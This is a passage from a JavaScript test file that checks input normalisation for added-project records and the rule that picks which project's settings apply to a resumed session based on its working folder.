  assert.deepEqual(normAdded([{ id: 'p_0123abcd', kept: 'forge/rtm-tracker', declined: false }, { id: 'p_89abcdef', kept: null, declined: true }]),
    [{ id: 'p_0123abcd', kept: 'forge/rtm-tracker', declined: false }, { id: 'p_89abcdef', kept: null, declined: true }]);
  // an id that is no project's, a repeat, a name with a line break or too long: left out or none
  assert.deepEqual(normAdded([{ id: '../x' }, { id: 'ws' }, { id: 'p_0123abcd', kept: 'a\nb' }, { id: 'p_0123abcd', kept: 'again' }, null, 'x', { id: 7 }, { id: 'p_89abcdef', kept: 'x'.repeat(201), declined: 'yes' }]),
    [{ id: 'ws', kept: null, declined: false }, { id: 'p_0123abcd', kept: null, declined: false }, { id: 'p_89abcdef', kept: null, declined: false }]);
  assert.deepEqual(normAdded(null), []);
  assert.deepEqual(normAdded({ added: [] }), []);
  assert.equal(normAdded(Array.from({ length: 100 }, (_, i) => ({ id: `p_${String(i).padStart(8, '0')}` }))).length, 64);
});

// JON-449: the project whose settings decide a resumed session's start is the one whose own folder it runs in (the
// backend's rule), the Workspace for the workspace, none for a folder that is no project's own; not known: the filed one
test('settingsProjectOf: the folder a session runs in decides, as the backend decides', () => {
  const ps = normProjects([{ id: 'p_0000aaaa', name: 'A', root: 'a' }, { id: 'p_0000bbbb', name: 'B', root: 'a/b' }]);
  assert.equal(settingsProjectOf('/workspace/a/b', 'p_0000aaaa', ps), 'p_0000bbbb');
  assert.equal(settingsProjectOf('/workspace/a', 'p_0000bbbb', ps), 'p_0000aaaa');
  assert.equal(settingsProjectOf('/workspace', 'p_0000aaaa', ps), 'ws');
  assert.equal(settingsProjectOf('/workspace/a/c', 'p_0000aaaa', ps), null, 'inside A but not its own folder: none');
  assert.equal(settingsProjectOf(undefined, 'p_0000aaaa', ps), 'p_0000aaaa', 'not known: the filed one');
  assert.equal(settingsProjectOf('', 'p_0000bbbb', ps), 'p_0000bbbb');
});
